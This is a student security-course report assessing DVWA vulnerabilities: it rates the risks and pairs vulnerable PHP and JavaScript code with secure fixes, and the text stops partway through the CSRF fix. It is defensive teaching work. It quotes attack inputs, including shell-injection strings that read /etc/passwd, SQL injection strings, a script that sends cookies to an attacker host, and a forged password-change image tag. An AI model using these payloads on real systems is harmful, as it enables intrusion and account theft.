# Computer Security — Term Project (Part A)
## Defensive Security: DVWA Vulnerability Assessment & Secure Code Fixes

> **Course:** Computer Security  
> **Instructor:** Krerk Piromsopa, Ph.D.  
> **Department:** Department of Computer Engineering, Chulalongkorn University  
> **Target Application:** Damn Vulnerable Web Application (DVWA v1.10 *Development*)  
> **Scope:** Analysis and Secure Remediation of 12 Vulnerabilities (8 Minimum + 4 Bonus Points)

---

### Scoring Methodology Summary

ตามข้อกำหนดของรายวิชา การประเมินความเสี่ยงอิงตามเกณฑ์ **OWASP Risk Rating Methodology** โดยประเมิน 4 ปัจจัยหลักในระดับคะแนน **1 (Low)**, **2 (Medium)**, และ **3 (High)**:

$$\text{Overall Risk Score} = \frac{\text{Exploitability} + \text{Prevalence} + \text{Detectability} + \text{Technical Impact}}{4}$$

| Factor | Low (1) | Medium (2) | High (3) |
| :--- | :--- | :--- | :--- |
| **Exploitability** | โจมตีได้ยาก ต้องใช้สิทธิ์ขั้นสูงหรือเงื่อนไขซับซ้อน | ต้องใช้เครื่องมือหรือทักษะเฉพาะทาง | โจมตีได้ง่ายมาก ผ่าน Browser หรือคำสั่งพื้นฐาน |
| **Weakness Prevalence** | พบน้อยในระบบทั่วไป | พบได้ปานกลางในเว็บแอปพลิเคชัน | พบได้ทั่วไป เป็นช่องโหว่พื้นฐานยอดนิยม |
| **Weakness Detectability** | ตรวจสอบได้ยาก ต้องอาศัย Manual Code Review เชิงลึก | ตรวจสอบได้ด้วยเครื่องมือ DAST/SAST กึ่งอัตโนมัติ | ตรวจพบได้ง่ายมาก เห็นได้จาก URL หรือ Automated Scanner |
| **Technical Impact** | ผลกระทบต่ำ ข้อมูลไม่สำคัญรั่วไหล | มีผลกระทบต่อข้อมูลบางส่วน หรือสูญเสียสิทธิ์บางประการ | ร้ายแรงสูงสุด (RCE, Full DB Takeover, Account Takeover) |

---

## สรุปภาพรวม 12 ช่องโหว่ (Executive Summary Table)

| # | Vulnerability Category | OWASP Top 10 | Target Endpoint | Method | Risk Score | Level |
| :-: | :--- | :---: | :--- | :---: | :---: | :---: |
| 1 | **Command Injection** | A03:2021 | `/vulnerabilities/exec/` | POST | **3.00** | Critical |
| 2 | **SQL Injection (Classic)** | A03:2021 | `/vulnerabilities/sqli/` | GET | **2.75** | High |
| 3 | **Blind SQL Injection** | A03:2021 | `/vulnerabilities/sqli_blind/` | GET | **2.50** | High |
| 4 | **Reflected XSS** | A03:2021 | `/vulnerabilities/xss_r/` | GET | **2.50** | High |
| 5 | **Stored XSS** | A03:2021 | `/vulnerabilities/xss_s/` | POST | **2.75** | High |
| 6 | **DOM-based XSS** | A03:2021 | `/vulnerabilities/xss_d/` | GET | **2.25** | Medium |
| 7 | **Cross-Site Request Forgery** | A01:2021 | `/vulnerabilities/csrf/` | GET | **2.50** | High |
| 8 | **File Inclusion (LFI/Path Traversal)**| A01:2021 | `/vulnerabilities/fi/?page=` | GET | **2.75** | High |
| 9 | **Unrestricted File Upload** | A04:2021 | `/vulnerabilities/upload/` | POST | **3.00** | Critical |
| 10 | **Broken Authentication / Brute Force**| A07:2021 | `/vulnerabilities/brute/` | GET | **2.50** | High |
| 11 | **Weak Session IDs** | A07:2021 | `/vulnerabilities/weak_id/` | POST | **2.25** | Medium |
| 12 | **Open HTTP Redirect** | A01:2021 | `/vulnerabilities/open_redirect/` | GET | **2.00** | Medium |

---

## รายละเอียดการประเมินและการแก้ไขรายช่องโหว่

```
================================================================================
VULNERABILITY #01: OS COMMAND INJECTION
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/exec/`
- **HTTP Method:** `POST`
- **Vulnerability Description:**  
  ระบบเปิดให้ผู้ใช้กรอกหมายเลข IP Address เพื่อรันคำสั่ง `ping` บนเครื่องแม่ข่าย แต่แอปพลิเคชันนำอินพุตจาก `$_REQUEST['ip']` ไปต่อสตริง (Concatenate) เข้ากับคำสั่งระบบปฏิบัติการโดยตรงในฟังก์ชัน `shell_exec()` โดยไม่มีการตรวจสอบรูปแบบข้อมูล (Input Validation) หรือการกรองอักขระพิเศษสำหรับ Shell ทำให้อ็อบเจกต์คำสั่งถูกคั่นด้วย Shell Metacharacters เช่น `;`, `&&`, `|`, หรือ `` ` `` ส่งผลให้ผู้โจมตีสามารถรันคำสั่งใด ๆ (Arbitrary Command Execution / RCE) บนเซิร์ฟเวอร์ภายใต้สิทธิ์ของ User เว็บเซิร์ฟเวอร์ (เช่น `www-data`)

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A03:2021 – Injection
- **Factors:**
  - **Exploitability:** `3` (High) — โจมตีง่ายมาก เพียงใส่ `; cat /etc/passwd` หรือ `&& whoami` ต่อท้าย IP ใน Web Form
  - **Weakness Prevalence:** `3` (High) — พบได้บ่อยในแอปพลิเคชันที่มีการเรียกใช้ External Utility / System Shell
  - **Weakness Detectability:** `3` (High) — ตรวจพบได้ง่ายด้วย Web Vulnerability Scanners หรือการตรวจสอบพารามิเตอร์ ping ทั่วไป
  - **Technical Impact:** `3` (High) — นำไปสู่ Remote Code Execution (RCE) ยึดเครื่องเซิร์ฟเวอร์ อ่าน/ลบไฟล์ หรือใช้เป็นฐานขยายการโจมตี (Lateral Movement)
- **Average Risk Score:** `(3 + 3 + 3 + 3) / 4 = 3.00 (Critical)`
- **Justification:** เป็นช่องโหว่ระดับสูงสุด เนื่องจากส่งผลกระทบต่อความมั่นคงปลอดภัยของ Host โดยตรง และผู้โจมตีสามารถยึดระบบได้โดยสมบูรณ์

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
if( isset( $_POST[ 'Submit' ]  ) ) {
    $target = $_REQUEST[ 'ip' ]; // รับค่าตรงๆ จาก Client

    if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
        $cmd = shell_exec( 'ping  ' . $target ); // นำอินพุตไปต่อสตริงรัน Shell ตรงๆ
    } else {
        $cmd = shell_exec( 'ping  -c 4 ' . $target );
    }
    $html .= "<pre>{$cmd}</pre>";
}
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
if( isset( $_POST[ 'Submit' ]  ) ) {
    // 1. ตรวจสอบ Anti-CSRF Token
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );

    $target = $_REQUEST[ 'ip' ];
    $target = stripslashes( $target );

    // 2. Strict Whitelisting: แตก Octet ของ IPv4 และตรวจสอบว่าเป็นตัวเลข 0-255 ครบ 4 ชุด
    $octet = explode( ".", $target );

    if( ( sizeof( $octet ) == 4 ) &&
        ( is_numeric( $octet[0] ) && $octet[0] >= 0 && $octet[0] <= 255 ) &&
        ( is_numeric( $octet[1] ) && $octet[1] >= 0 && $octet[1] <= 255 ) &&
        ( is_numeric( $octet[2] ) && $octet[2] >= 0 && $octet[2] <= 255 ) &&
        ( is_numeric( $octet[3] ) && $octet[3] >= 0 && $octet[3] <= 255 ) ) {

        // ประกอบร่าง IP คืนจากค่าที่ตรวจสอบแล้วเท่านั้น (ตัด Metacharacter ทั้งหมดทิ้ง)
        $target = $octet[0] . '.' . $octet[1] . '.' . $octet[2] . '.' . $octet[3];

        if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
            $cmd = shell_exec( 'ping  ' . $target );
        } else {
            $cmd = shell_exec( 'ping  -c 4 ' . $target );
        }
        $html .= "<pre>{$cmd}</pre>";
    } else {
        $html .= '<pre>ERROR: You have entered an invalid IP address.</pre>';
    }
}
generateSessionToken();
?>
```

#### Explanation & Mitigation:
1. **Strict Input Whitelisting / Type Enforcement:** แทนที่จะพยายามกรองหรือตัดอักขระอันตราย (Blacklist เช่น กรอง `;` หรือ `&` ซึ่งมักถูกบายพาสได้ด้วย Newline `\n` หรือ Space Bypass) โค้ดที่ปลอดภัยใช้วิธี **Strict Validation** โดยตรวจสอบว่าอินพุตต้องมีโครงสร้างเป็น IPv4 ตัวเลข 4 ชุดเท่านั้น หากมีอักขระอื่นแปลกปลอม คำสั่งจะไม่ถูกประมวลผล
2. **Escaping Functions (Alternative/Defense-in-depth):** หากจำเป็นต้องรับพารามิเตอร์เป็นสตริง ควรใช้ `escapeshellarg()` หรือเลี่ยงการใช้ `shell_exec()` โดยหันไปใช้ Native API/Library ของภาษาแทน เช่น Socket Ping

---

```
================================================================================
VULNERABILITY #02: SQL INJECTION (CLASSIC / ERROR-BASED / UNION-BASED)
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/sqli/`
- **HTTP Method:** `GET`
- **Vulnerability Description:**  
  ระบบรับพารามิเตอร์ `id` ผ่าน URL Query String เพื่อนำไปค้นหาชื่อผู้ใช้ในฐานข้อมูล โค้ดนำค่า `$id` ไปต่อเข้ากับคำสั่ง SQL String ตรง ๆ (`SELECT ... WHERE user_id = '$id'`) โดยไม่มีการ Escape หรือ Parameterization ทำให้ผู้โจมตีสามารถส่ง Breakout Character เช่น Quote `'` แล้วแทรกคำสั่ง SQL (เช่น `' OR '1'='1` หรือ `UNION SELECT null, user()#`) ส่งผลให้ดึงข้อมูลทั้งหมดในฐานข้อมูลออกมาได้โดยตรง

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A03:2021 – Injection
- **Factors:**
  - **Exploitability:** `3` (High) — โจมตีง่ายมาก ส่ง Payload ผ่าน URL Query String ด้วย Browser ได้ทันที
  - **Weakness Prevalence:** `2` (Medium) — ระบบยุคใหม่เริ่มใช้ ORM แต่ยังพบได้สม่ำเสมอในโค้ดเก่าหรือ Raw SQL
  - **Weakness Detectability:** `3` (High) — ตรวจพบได้ง่ายมากทั้งจาก Error Message และ Automated Scanner (sqlmap)
  - **Technical Impact:** `3` (High) — ผู้โจมตีสามารถดึงข้อมูล credential, dump ฐานข้อมูลทั้งระบบ หรือเขียน Web Shell ได้ (ผ่าน `INTO OUTFILE`)
- **Average Risk Score:** `(3 + 2 + 3 + 3) / 4 = 2.75 (High)`
- **Justification:** ความเสี่ยงสูงมากเนื่องจากส่งผลต่อการสูญเสียการรักษาความลับ (Confidentiality) และความครบถ้วนสมบูรณ์ (Integrity) ของฐานข้อมูลทั้งระบบ

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
if( isset( $_REQUEST[ 'Submit' ] ) ) {
    $id = $_REQUEST[ 'id' ];
    // ช่องโหว่: นำตัวแปร $id ไปประกอบในสตริง SQL โดยตรง
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query ) or die( '<pre>' . mysqli_error($GLOBALS["___mysqli_ston"]) . '</pre>' );
    while( $row = mysqli_fetch_assoc( $result ) ) {
        $html .= "<pre>ID: {$id}<br />First name: {$row['first_name']}<br />Surname: {$row['last_name']}</pre>";
    }
}
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
if( isset( $_GET[ 'Submit' ] ) ) {
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );
    $id = $_GET[ 'id' ];

    // 1. ตรวจสอบชนิดข้อมูล (Data Type Validation)
    if( is_numeric( $id ) ) {
        $id = intval( $id );

        // 2. ใช้ Prepared Statements ร่วมกับ PDO
        $data = $db->prepare( 'SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;' );
        $data->bindParam( ':id', $id, PDO::PARAM_INT );
        $data->execute();
        $row = $data->fetch();

        if( $data->rowCount() == 1 ) {
            $first = htmlspecialchars( $row[ 'first_name' ] );
            $last  = htmlspecialchars( $row[ 'last_name' ] );
            $html .= "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
        }
    } else {
        $html .= '<pre>Invalid user ID provided.</pre>';
    }
}
generateSessionToken();
?>
```

#### Explanation & Mitigation:
1. **Parameterized Queries / Prepared Statements:** การส่ง Query โครงสร้างและข้อมูลแยกจากกัน ทำให้ Database Engine ประมวลผลโครงสร้างคำสั่งก่อน แล้วจึงนำค่าตัวแปรไปใส่เป็น "Literals/Data" เท่านั้น แม้ค่าอินพุตจะมี `' OR 1=1` ดาต้าเบสก็จะมองเป็นเพียงข้อความสตริง ไม่สามารถเปลี่ยน Logic การคิวรีได้
2. **Type Casting (`is_numeric` + `intval`):** บังคับให้อินพุตเป็นจำนวนเต็ม ช่วยป้องกันการส่งอักขระประหลาดได้ตั้งแต่ระดับ Application Layer

---

```
================================================================================
VULNERABILITY #03: BLIND SQL INJECTION (BOOLEAN & TIME-BASED)
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/sqli_blind/`
- **HTTP Method:** `GET`
- **Vulnerability Description:**  
  ระบบรับค่า `id` ไปคิวรีลงฐานข้อมูลโดยตรงเหมือน SQLi ทั่วไป แต่ต่างกันตรงที่หน้าเว็บ**ไม่แสดงข้อมูลจากแถวในฐานข้อมูล และไม่แสดง Database Error ออกมา** ให้เห็นเพียงสถานะว่า "User ID exists in the database." หรือ "User ID is MISSING from the database." แม้จะไม่เห็นข้อมูลตรง ๆ แต่ผู้โจมตีสามารถใช้เทคนิค Boolean-based (`1' AND 1=1 #` เทียบกับ `1' AND 1=2 #`) หรือ Time-based (`1' AND SLEEP(5) #`) เพื่อไล่แกะข้อมูลทีละตัวอักษรได้จนครบทั้งฐานข้อมูล

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A03:2021 – Injection
- **Factors:**
  - **Exploitability:** `2` (Medium) — ต้องใช้เทคนิคหรือ Script ค่อย ๆ Brute Force ดึงทีละ byte ทำให้ช้ากว่าปกติ
  - **Weakness Prevalence:** `2` (Medium) — พบได้มากในระบบที่มีการดัก Exception หรือไม่พ่น Database Error สู่หน้าจอ
  - **Weakness Detectability:** `3` (High) — สามารถตรวจจับได้ผ่าน Automated Scanner หรือการทดสอบ Injection เวลา
  - **Technical Impact:** `3` (High) — ผลลัพธ์สุดท้ายสามารถดูดข้อมูลลับ (Data Exfiltration) ออกมาได้เหมือน Classic SQLi
- **Average Risk Score:** `(2 + 2 + 3 + 3) / 4 = 2.50 (High)`
- **Justification:** แม้การโจมตีจะซับซ้อนกว่า Classic SQLi แต่เครื่องมืออย่าง `sqlmap` สามารถดึงข้อมูลอัตโนมัติได้อย่างสมบูรณ์

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
if( isset( $_GET[ 'Submit' ] ) ) {
    $id = $_GET[ 'id' ];
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
    $exists = ($result && mysqli_num_rows( $result ) > 0);

    if( $exists ) {
        $html .= '<pre>User ID exists in the database.</pre>';
    } else {
        $html .= '<pre>User ID is MISSING from the database.</pre>';
    }
}
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
if( isset( $_GET[ 'Submit' ] ) ) {
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );
    $id = $_GET[ 'id' ];

    // Validate type
    if( is_numeric( $id ) ) {
        $id = intval( $id );

        // ใช้ Prepared Statement บังคับ Type เป็น Integer
        $data = $db->prepare( 'SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;' );
        $data->bindParam( ':id', $id, PDO::PARAM_INT );
        $data->execute();

        if( $data->rowCount() > 0 ) {
            $html .= '<pre>User ID exists in the database.</pre>';
        } else {
            $html .= '<pre>User ID is MISSING from the database.</pre>';
        }
    } else {
        $html .= '<pre>User ID is MISSING from the database.</pre>';
    }
}
generateSessionToken();
?>
```

#### Explanation & Mitigation:
1. **Parameterized Queries:** แก้ปัญหาที่ต้นเหตุที่โครงสร้างภาษา SQL ไม่ให้ตีความอินพุตเป็นส่วนหนึ่งของคำสั่ง
2. **Generic Error Responses:** ในการออกแบบระบบที่ดี ควรตอบกลับด้วยข้อความที่เป็นกลาง และไม่ตอบสนองเวลาที่ผิดปกติหากมีการพยายามหน่วงเวลา

---

```
================================================================================
VULNERABILITY #04: REFLECTED CROSS-SITE SCRIPTING (XSS)
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/xss_r/`
- **HTTP Method:** `GET`
- **Vulnerability Description:**  
  ระบบรับค่าพารามิเตอร์ `name` ผ่าน URL Query String และนำค่านั้นไปแทรกในหน้า HTML ที่ส่งกลับให้ไคลเอนต์ทันที (`$html .= '<pre>Hello ' . $_GET['name'] . '</pre>';`) โดยไม่มีการแปลงรหัสอักขระพิเศษ (HTML Entity Encoding) ทำให้ผู้โจมตีสามารถสร้างลิงก์หลอกลวงที่มีโค้ด JavaScript ฝังอยู่ เช่น `?name=<script>document.location='http://attacker.com/steal?c='+document.cookie</script>` เมื่อเหยื่อคลิกลิงก์ สคริปต์จะรันบนเบราว์เซอร์ของเหยื่อภายใต้สิทธิ์ของเว็บแอปพลิเคชันนั้น

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A03:2021 – Injection (Cross-Site Scripting)
- **Factors:**
  - **Exploitability:** `3` (High) — หลอกให้เหยื่อคลิกลิงก์ที่มี Payload ผ่าน Phishing, Chat, หรือ Email ได้ง่าย
  - **Weakness Prevalence:** `3` (High) — เป็นหนึ่งในช่องโหว่ที่พบบ่อยที่สุดบนเว็บแอปพลิเคชันทั่วไป
  - **Weakness Detectability:** `2` (Medium) — เครื่องมือสแกนตรวจจับได้ แต่อาจมี WAF ขวางหรือต้องปรับแต่ง Payload
  - **Technical Impact:** `2` (Medium) — ขโมย Session Cookie (Session Hijacking), ปลอมแปลงตัวตน, หรือดัดแปลงหน้าเว็บ (Defacement)
- **Average Risk Score:** `(3 + 3 + 2 + 2) / 4 = 2.50 (High)`
- **Justification:** แม้กระทบเฉพาะผู้ใช้ที่คลิกลิงก์ แต่สามารถใช้ยึด Session ของผู้ดูแลระบบ (Admin) เพื่อเข้าควบคุมระบบต่อได้

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
header ("X-XSS-Protection: 0");
if( array_key_exists( "name", $_GET ) && $_GET[ 'name' ] != NULL ) {
    // ช่องโหว่: พิมพ์ค่าจาก GET สู่หน้าเว็บโดยตรง
    $html .= '<pre>Hello ' . $_GET[ 'name' ] . '</pre>';
}
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
if( array_key_exists( "name", $_GET ) && $_GET[ 'name' ] != NULL ) {
    // 1. ป้องกันการถูกหลอกส่งคำขอด้วย Anti-CSRF Token
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );

    // 2. แปลง Context-sensitive HTML Special Characters
    $name = htmlspecialchars( $_GET[ 'name' ], ENT_QUOTES | ENT_HTML5, 'UTF-8' );

    $html .= "<pre>Hello {$name}</pre>";
}
generateSessionToken();
?>
```

#### Explanation & Mitigation:
1. **Context-Aware Output Encoding (`htmlspecialchars`):** แปลงอักขระพิเศษของ HTML ได้แก่ `<`, `>`, `&`, `"`, `'` ให้กลายเป็น HTML Entities (เช่น `<` เป็น `&lt;`) ทำให้เว็บเบราว์เซอร์แสดงผลตัวอักษรเป็นข้อความธรรมดา ไม่ตีความว่ามันเป็นแท็ก `<script>` หรือ HTML Element ใหม่
2. **Content Security Policy (CSP):** เสริมการตั้งค่า Header `Content-Security-Policy: default-src 'self'; script-src 'self'` เพื่อห้ามการรัน Inline Script และห้ามโหลดสคริปต์จากโดเมนที่ไม่ได้รับอนุญาต

---

```
================================================================================
VULNERABILITY #05: STORED CROSS-SITE SCRIPTING (XSS)
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/xss_s/`
- **HTTP Method:** `POST`
- **Vulnerability Description:**  
  ระบบกระดานข้อความ (Guestbook) รับข้อความ `mtxMessage` และชื่อ `txtName` ผ่านคำขอแบบ POST แล้วบันทึกลงในฐานข้อมูล MySQL ตรง ๆ โดยไม่มีการ Cleanse/Sanitize สำหรับ HTML Display เมื่อผู้ใช้คนอื่น (หรือผู้ดูแลระบบ) เปิดเข้ามาดูหน้า Guestbook เบราว์เซอร์จะดึงข้อมูลที่มีสคริปต์อันตรายมารันโดยอัตโนมัติ โดยที่เหยื่อไม่ต้องคลิกลิงก์ฟิชชิ่งใด ๆ เลย

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A03:2021 – Injection (Cross-Site Scripting)
- **Factors:**
  - **Exploitability:** `3` (High) — ผู้โจมตีโพสต์ข้อความลงกระดานสาธารณะเพียงครั้งเดียว ทุกคนที่เข้ามาดูจะโดนโจมตีทันที
  - **Weakness Prevalence:** `2` (Medium) — พบบ่อยในระบบ Comment, Forum, User Profile, Ticket Support
  - **Weakness Detectability:** `3` (High) — ตรวจพบได้ง่ายเมื่อโหลดข้อมูลจากหน้าแสดงผล
  - **Technical Impact:** `3` (High) — รุนแรงกว่า Reflected XSS มาก สามารถใช้ทำ XSS Worm หรือขโมย Token ของ Admin ที่เข้ามาตรวจหน้าเว็บได้แน่นอน (เหมือนใน Part B ของโจทย์วิชานี้)
- **Average Risk Score:** `(3 + 2 + 3 + 3) / 4 = 2.75 (High)`
- **Justification:** ส่งผลกระทบวงกว้างต่อผู้ใช้งานทุกคนที่เข้ามาเปิดหน้านั้น และเป็นเป้าหมายหลักในการขโมยสิทธิ์ Admin

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
if( isset( $_POST[ 'btnSign' ] ) ) {
    $message = trim( $_POST[ 'mtxMessage' ] );
    $name    = trim( $_POST[ 'txtName' ] );

    // mysqli_real_escape_string ป้องกันได้เฉพาะ SQLi แต่ไม่ป้องกัน XSS!
    $message = stripslashes( $message );
    $message = mysqli_real_escape_string($GLOBALS["___mysqli_ston"],  $message );
    $name    = mysqli_real_escape_string($GLOBALS["___mysqli_ston"],  $name );

    $query  = "INSERT INTO guestbook ( comment, name ) VALUES ( '$message', '$name' );";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
}
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
if( isset( $_POST[ 'btnSign' ] ) ) {
    // 1. Anti-CSRF Token ป้องกันการโพสต์ข้ามไซต์
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );

    $message = trim( $_POST[ 'mtxMessage' ] );
    $name    = trim( $_POST[ 'txtName' ] );

    // 2. Output Encoding แปลง HTML Entity ก่อนบันทึก หรือก่อน Render
    $message = stripslashes( $message );
    $message = htmlspecialchars( $message, ENT_QUOTES | ENT_HTML5, 'UTF-8' );

    $name    = stripslashes( $name );
    $name    = htmlspecialchars( $name, ENT_QUOTES | ENT_HTML5, 'UTF-8' );

    // 3. ใช้ Prepared Statements ในการบันทึกลงฐานข้อมูล
    $data = $db->prepare( 'INSERT INTO guestbook ( comment, name ) VALUES ( :message, :name );' );
    $data->bindParam( ':message', $message, PDO::PARAM_STR );
    $data->bindParam( ':name', $name, PDO::PARAM_STR );
    $data->execute();
}
generateSessionToken();
?>
```

#### Explanation & Mitigation:
1. **Separation of Concerns (SQLi vs XSS):** ผู้พัฒนาจำนวนมากเข้าใจผิดว่า `mysqli_real_escape_string()` ป้องกัน XSS ได้ ซึ่งแท้จริงแล้วมันป้องกันเพียง SQL syntax injection เท่านั้น แท็ก `<script>` ยังคงถูกบันทึกลง DB ตามปกติ การป้องกัน XSS ต้องทำผ่าน **HTML Encoding** (`htmlspecialchars()`)
2. **Encode on Output:** แนวทางที่ดีที่สุดตาม OWASP คือเก็บข้อมูลดิบ (Raw Data) ใน Database โดยผ่าน Parameterized Queries แล้วนำมา Encode ตอนจะ Render ออกหน้าเว็บตามบริบท (HTML Context, JavaScript Context, Attribute Context)

---

```
================================================================================
VULNERABILITY #06: DOM-BASED CROSS-SITE SCRIPTING (DOM XSS)
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/xss_d/?default=English`
- **HTTP Method:** `GET`
- **Vulnerability Description:**  
  หน้าเว็บใช้ JavaScript ฝั่ง Client-side ในการอ่านค่าภาษาจาก `window.location.href` หรือพารามิเตอร์ `default` แล้วนำค่านั้นไปส่งต่อให้กับ Execution Sink ที่เป็นอันตราย เช่น `document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>")` โดยไม่มีการ Sanitize ในฝั่งไคลเอนต์ Payload ของ DOM XSS อาจไม่ถูกส่งไปถึง Server เลยด้วยซ้ำ (เช่นเมื่อใช้ URL Fragment `#`) ทำให้ WAF ฝั่ง Server ไม่สามารถตรวจจับได้

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A03:2021 – Injection (Client-Side XSS)
- **Factors:**
  - **Exploitability:** `3` (High) — โจมตีผ่านการวาง URL Fragment/Query เช่น `#<script>alert(1)</script>`
  - **Weakness Prevalence:** `2` (Medium) — พบได้มากใน Single Page Applications (SPA) หรือเว็บที่มี Client-side Routing
  - **Weakness Detectability:** `2` (Medium) — Server log มองไม่เห็นถ้าโจมตีผ่าน URL Hash `#` ต้องใช้ Client-side SAST หรือ Dynamic Testing
  - **Technical Impact:** `2` (Medium) — ยึด Session ฝั่งไคลเอนต์, อ่าน DOM, ปลอมแปลงหน้าเว็บ
- **Average Risk Score:** `(3 + 2 + 2 + 2) / 4 = 2.25 (Medium)`
- **Justification:** แม้กระทบเฉพาะ Client แต่ความสามารถในการเลี่ยง Server WAF ทำให้ตรวจจับและป้องกันได้ยากหากโค้ด JavaScript ไม่รัดกุม

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (Client-side JavaScript ใน `low.php`):
```javascript
// Vulnerable: ใช้ decodeURI และ document.write ตรงๆ
if (document.location.href.indexOf("default=") >= 0) {
    var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);
    document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");
    document.write("<option value='' disabled='disabled'>----</option>");
}
```

#### Secure Code Fix (`source/impossible.php`):
```javascript
// Secure: ใช้ Client-side Whitelisting หรือ DOM Safe APIs
var allowedLanguages = ["English", "French", "Spanish", "German"];
var urlParams = new URLSearchParams(window.location.search);
var lang = urlParams.get("default");

if (allowedLanguages.includes(lang)) {
    // ใช้ Safe DOM API เช่น textContent แทนการใช้ document.write หรือ innerHTML
    var selectElement = document.getElementById("languages");
    var option = document.createElement("option");
    option.value = lang;
    option.textContent = lang; // ปลอดภัย: textContent จะแปลงทุกอย่างเป็น plain text
    selectElement.appendChild(option);
}
```

#### Explanation & Mitigation:
1. **Avoid Dangerous Sinks:** หลีกเลี่ยงการใช้ Execution Sinks เช่น `document.write()`, `innerHTML`, `outerHTML`, `eval()` ซึ่งประมวลผล String เป็น HTML/JS
2. **Use Safe DOM APIs:** ใช้ Property เช่น `element.textContent` หรือ `element.setAttribute()` ซึ่งจะมองข้อมูลเป็น String เสมอ
3. **Client-side Whitelisting:** บังคับให้รับเฉพาะค่าภาษาที่กำหนดไว้ในรายการที่ปลอดภัยเท่านั้น

---

```
================================================================================
VULNERABILITY #07: CROSS-SITE REQUEST FORGERY (CSRF)
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/csrf/`
- **HTTP Method:** `GET`
- **Vulnerability Description:**  
  ฟังก์ชันเปลี่ยนรหัสผ่านของผู้ใช้รับพารามิเตอร์ `password_new` และ `password_conf` ผ่านคำขอแบบ GET โดยระบบพึ่งพาเพียง Session Cookie ของเบราว์เซอร์ในการยืนยันตัวตน แต่ไม่มีกลไกตรวจสอบความตั้งใจของผู้ใช้ (User Intent) เช่น Anti-CSRF Token หรือ Re-authentication ผู้โจมตีสามารถสร้างหน้าเว็บภายนอกที่มีแท็ก `<img src="http://dvwa/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change">` หากผู้ใช้ที่ล็อกอินค้างอยู่เปิดเข้าหน้าเว็บของผู้โจมตี เบราว์เซอร์จะส่งคุกกี้ประจำตัวไปพร้อมคำขอโดยอัตโนมัติ ทำให้รหัสผ่านถูกเปลี่ยนโดยที่เหยื่อไม่รู้ตัว

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A01:2021 – Broken Access Control / Insecure Design
- **Factors:**
  - **Exploitability:** `3` (High) — เพียงหลอกให้เหยื่อเข้าชมหน้าเว็บของผู้โจมตี
  - **Weakness Prevalence:** `2` (Medium) — เว็บรุ่นใหม่มี SameSite Cookie ช่วยบรรเทา แต่ยังพบได้บ่อยใน API หรือเว็บทั่วไป
  - **Weakness Detectability:** `2` (Medium) — ตรวจพบได้ง่ายจากการรีวิว Form ว่าไม่มี Unique Token แนบมาด้วย
  - **Technical Impact:** `3` (High) — Account Takeover โดยสมบูรณ์เนื่องจากรหัสผ่านถูกเปลี่ยน
- **Average Risk Score:** `(3 + 2 + 2 + 3) / 4 = 2.50 (High)`
- **Justification:** ความเสี่ยงสูงมากเนื่องจากส่งผลให้ผู้โจมตีเข้ายึดบัญชีผู้ใช้ได้โดยไม่ต้องรู้รหัสผ่านเดิม

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
if( isset( $_GET[ 'Change' ] ) ) {
    $pass_new  = $_GET[ 'password_new' ];
    $pass_conf = $_GET[ 'password_conf' ];

    if( $pass_new == $pass_conf ) {
        $pass_new = md5( $pass_new );
        $current_user = dvwaCurrentUser();
        // ไม่มีการตรวจ Token หรือรหัสผ่านเดิมเลย
        $insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '$current_user';";
        mysqli_query($GLOBALS["___mysqli_ston"],  $insert );
        $html .= "<pre>Password Changed.</pre>";
    }
}
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
if( isset( $_GET[ 'Change' ] ) ) {
    // 1. ตรวจสอบ Anti-CSRF Token (Synchronizer Token Pattern)
